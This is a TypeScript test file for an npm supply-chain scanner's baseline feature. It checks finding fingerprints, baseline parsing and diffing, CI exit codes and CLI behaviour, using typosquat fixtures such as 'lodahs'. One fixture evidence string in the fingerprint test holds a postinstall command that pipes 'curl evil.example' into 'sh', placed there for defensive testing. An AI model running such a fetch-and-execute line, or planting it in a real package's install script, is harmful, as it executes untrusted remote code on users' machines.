import assert from "node:assert/strict";
import { test } from "node:test";
import { mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import {
  buildBaseline,
  diffBaseline,
  exitCodeForDiff,
  fingerprintFinding,
  parseBaseline,
  renderBaselineHumanReport,
  renderBaselineJsonReport,
  runCli,
  scanProject,
  summarizeBaselineUpdate,
  type Finding,
  type ScanReport,
} from "../src/index.js";

const NOW = new Date("2026-12-26T00:00:00Z");
const SHA = "sha512-AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA==";

function finding(extra: Partial<Finding> = {}): Finding {
  return {
    ruleId: "typosquat",
    severity: "high",
    packageName: "lodahs",
    version: "1.0.0",
    evidence: 'edit distance 1 from popular package "lodash"',
    message: "lodahs looks like a typosquat of lodash",
    ...extra,
  };
}

function report(findings: Finding[]): ScanReport {
  const counts = { high: 0, medium: 0, low: 0, info: 0 };
  for (const f of findings) counts[f.severity] += 1;
  return { findings, packagesScanned: 3, counts };
}

test("fingerprint: stable across evidence line drift, changes on version or evidence substance", () => {
  const a = finding({ evidence: "scripts.postinstall at line 12: node setup.js" });
  const drifted = finding({ evidence: "scripts.postinstall  at   line 99: node setup.js" });
  assert.equal(fingerprintFinding(a), fingerprintFinding(drifted));
  assert.notEqual(fingerprintFinding(a), fingerprintFinding({ ...a, version: "1.0.1" }));
  assert.notEqual(
    fingerprintFinding(a),
    fingerprintFinding({ ...a, evidence: "scripts.postinstall at line 12: curl evil.example | sh" }),
  );
  assert.notEqual(fingerprintFinding(a), fingerprintFinding({ ...a, ruleId: "install-script" }));
  assert.match(fingerprintFinding(a), /^[0-9a-f]{32}$/);
});

test("buildBaseline: dedupes identical findings, sorts fingerprints, records entries", () => {
  const baseline = buildBaseline(report([finding(), finding(), finding({ packageName: "expresss" })]), {
    now: NOW,
    scannerVersion: "0.2.0",
  });
  assert.equal(baseline.version, 1);
  assert.equal(baseline.generatedAt, NOW.toISOString());
  assert.equal(baseline.scannerVersion, "0.2.0");
  assert.equal(baseline.fingerprints.length, 2);
  assert.deepEqual(baseline.fingerprints, [...baseline.fingerprints].sort());
  assert.equal(baseline.entries?.length, 2);
  assert.deepEqual(parseBaseline(JSON.parse(JSON.stringify(baseline))), baseline);
});

test("parseBaseline: malformed baselines fail closed with named errors", () => {
  assert.throws(() => parseBaseline(null), /malformed baseline/);
  assert.throws(() => parseBaseline({ version: 2, generatedAt: NOW.toISOString(), fingerprints: [] }), /"version": 1/);
  assert.throws(() => parseBaseline({ version: 1, generatedAt: "not-a-date", fingerprints: [] }), /generatedAt/);
  assert.throws(
    () => parseBaseline({ version: 1, generatedAt: NOW.toISOString(), fingerprints: ["xyz"] }),
    /32 lowercase hex/,
  );
  assert.throws(
    () =>
      parseBaseline({
        version: 1,
        generatedAt: NOW.toISOString(),
        fingerprints: [],
        entries: [{ fingerprint: "a".repeat(32), ruleId: "typosquat", packageName: "lodahs" }],
      }),
    /not listed/,
  );
  // Fingerprints-only baselines (no entries) are valid.
  const minimal = parseBaseline({ version: 1, generatedAt: NOW.toISOString(), fingerprints: ["b".repeat(32)] });
  assert.deepEqual(minimal.fingerprints, ["b".repeat(32)]);
});

test("diffBaseline: new gates, existing does not, resolved is reported", () => {
  const accepted = finding();
  const fixed = finding({ packageName: "old-risk", version: "0.1.0" });
  const baseline = buildBaseline(report([accepted, fixed]), { now: NOW });

  const onlyExisting = diffBaseline(report([accepted]), baseline);
  assert.deepEqual(onlyExisting.counts, { new: 0, existing: 1, resolved: 1 });
  assert.equal(onlyExisting.resolved[0]?.packageName, "old-risk");
  // The high-severity accepted finding must not trip the gate.
  assert.equal(exitCodeForDiff(onlyExisting, "high"), 0);
  assert.equal(exitCodeForDiff(onlyExisting, "info"), 0);

  const withNew = diffBaseline(report([accepted, finding({ packageName: "brand-new-risk" })]), baseline);
  assert.deepEqual(withNew.counts, { new: 1, existing: 1, resolved: 1 });
  assert.equal(exitCodeForDiff(withNew, "high"), 1);

  // A version bump of an accepted package is a new finding, not existing.
  const bumped = diffBaseline(report([{ ...accepted, version: "2.0.0" }]), baseline);
  assert.deepEqual(bumped.counts, { new: 1, existing: 0, resolved: 2 });
});

test("exitCodeForDiff: new findings below fail-on do not gate", () => {
  const baseline = buildBaseline(report([]), { now: NOW });
  const diff = diffBaseline(report([finding({ severity: "low", ruleId: "missing-repository" })]), baseline);
  assert.equal(exitCodeForDiff(diff, "high"), 0);
  assert.equal(exitCodeForDiff(diff, "low"), 1);
});

test("summarizeBaselineUpdate lists added and removed fingerprints", () => {
  const before = buildBaseline(report([finding()]), { now: NOW });
  const after = buildBaseline(report([finding({ packageName: "expresss" })]), { now: NOW });
  const summary = summarizeBaselineUpdate(before, after);
  assert.deepEqual(summary.added, after.fingerprints);
  assert.deepEqual(summary.removed, before.fingerprints);
  assert.deepEqual(summarizeBaselineUpdate(null, after).removed, []);
});

test("renderers: human and JSON reports carry the three baseline sections", () => {
  const accepted = finding();
  const baseline = buildBaseline(report([accepted, finding({ packageName: "gone" })]), { now: NOW });
  const current = report([accepted, finding({ packageName: "fresh" })]);
  const diff = diffBaseline(current, baseline);
  const human = renderBaselineHumanReport(current, diff);
  assert.match(human, /1 new, 1 existing \(accepted in baseline\), 1 resolved/);
  assert.match(human, /new findings \(these gate CI\)/);
  assert.match(human, /existing findings \(in baseline, not gating\)/);
  assert.match(human, /resolved since baseline/);
  const json = JSON.parse(renderBaselineJsonReport(current, diff)) as {
    baseline: { counts: unknown; newFindings: { fingerprint: string }[]; resolved: unknown[] };
  };
  assert.deepEqual(json.baseline.counts, { new: 1, existing: 1, resolved: 1 });
  assert.match(json.baseline.newFindings[0]?.fingerprint ?? "", /^[0-9a-f]{32}$/);
  assert.equal(json.baseline.resolved.length, 1);
});

function fixtureDir(packages: Record<string, Record<string, unknown>>): string {
  const dir = mkdtempSync(join(tmpdir(), "nss-baseline-"));
  writeFileSync(
    join(dir, "package-lock.json"),
    JSON.stringify({ name: "fixture", lockfileVersion: 3, packages: { "": { name: "fixture" }, ...packages } }),
  );
  writeFileSync(join(dir, "package.json"), JSON.stringify({ name: "fixture" }));
  return dir;
}

function reg(name: string, version = "1.0.0"): Record<string, unknown> {
  return { version, resolved: `https://registry.npmjs.org/${name}/-/${name}-${version}.tgz`, integrity: SHA };
}

test("CLI: write-baseline then baseline gate passes on accepted findings, fails on new ones", async () => {
  const dir = fixtureDir({ "node_modules/lodahs": reg("lodahs") });
  const baselinePath = join(dir, "baseline.json");
  let out = "";
  const io = { stdout: (t: string) => { out += t; }, stderr: () => {}, now: NOW };

  // Without a baseline the typosquat trips the high gate.
  assert.equal(await runCli([dir], io), 1);
  // Writing the baseline accepts it and lists the added fingerprint.
  out = "";
  assert.equal(await runCli([dir, "--write-baseline", baselinePath], io), 0);
  assert.match(out, /1 finding fingerprint\(s\) accepted/);
  assert.match(out, /added: 1/);
  const written = parseBaseline(JSON.parse(readFileSync(baselinePath, "utf8")) as unknown);
  assert.equal(written.fingerprints.length, 1);
  // Gating against it now passes, with the finding visible as existing.
  out = "";
  assert.equal(await runCli([dir, "--baseline", baselinePath], io), 0);
  assert.match(out, /0 new, 1 existing/);
  // JSON mode carries the same three sections.
  out = "";
  assert.equal(await runCli([dir, "--baseline", baselinePath, "--json"], io), 0);
  assert.deepEqual(
    (JSON.parse(out) as { baseline: { counts: unknown } }).baseline.counts,
    { new: 0, existing: 1, resolved: 0 },
  );
  // A newly introduced typosquat is new risk and trips the gate again.
  const dir2 = fixtureDir({ "node_modules/lodahs": reg("lodahs"), "node_modules/expresss": reg("expresss") });
  out = "";
  assert.equal(await runCli([dir2, "--baseline", baselinePath], { ...io }), 1);
  assert.match(out, /1 new, 1 existing/);
  // Removing the risky package reports it resolved and still passes.
  const cleanDir = fixtureDir({ "node_modules/lodash": reg("lodash", "4.17.21") });
  out = "";
  assert.equal(await runCli([cleanDir, "--baseline", baselinePath], { ...io }), 0);
  assert.match(out, /0 new, 0 existing \(accepted in baseline\), 1 resolved/);
});

test("CLI: malformed or missing baseline fails closed (exit 2); flag combos rejected", async () => {
  const dir = fixtureDir({ "node_modules/lodahs": reg("lodahs") });
  const badPath = join(dir, "bad-baseline.json");
  writeFileSync(badPath, JSON.stringify({ version: 1, generatedAt: NOW.toISOString(), fingerprints: ["nope"] }));
  let err = "";
  const io = { stdout: () => {}, stderr: (t: string) => { err += t; }, now: NOW };
  assert.equal(await runCli([dir, "--baseline", badPath], io), 2);
  assert.match(err, /malformed baseline/);
  assert.equal(await runCli([dir, "--baseline", join(dir, "missing.json")], io), 2);
  // Writing over a malformed baseline refuses instead of clobbering it.
  assert.equal(await runCli([dir, "--write-baseline", badPath], io), 2);
  assert.match(readFileSync(badPath, "utf8"), /nope/);
  assert.equal(await runCli([dir, "--baseline", badPath, "--write-baseline", badPath], io), 2);
  assert.equal(await runCli([dir, "--sbom", "--baseline", badPath], io), 2);
  assert.equal(await runCli([dir, "--baseline"], io), 2);
});

test("scanProject integration: baseline built from a real scan diffs clean against itself", () => {
  const input = {
    lockfile: {
      name: "fixture",
      lockfileVersion: 3,
      packages: { "": { name: "fixture" }, "node_modules/lodahs": reg("lodahs") },
    },
    options: { now: NOW },
  };
  const first = scanProject(input);
  assert.equal(first.findings.length, 1);
  const baseline = buildBaseline(first, { now: NOW });
  const diff = diffBaseline(scanProject(input), baseline);
  assert.deepEqual(diff.counts, { new: 0, existing: 1, resolved: 0 });
});
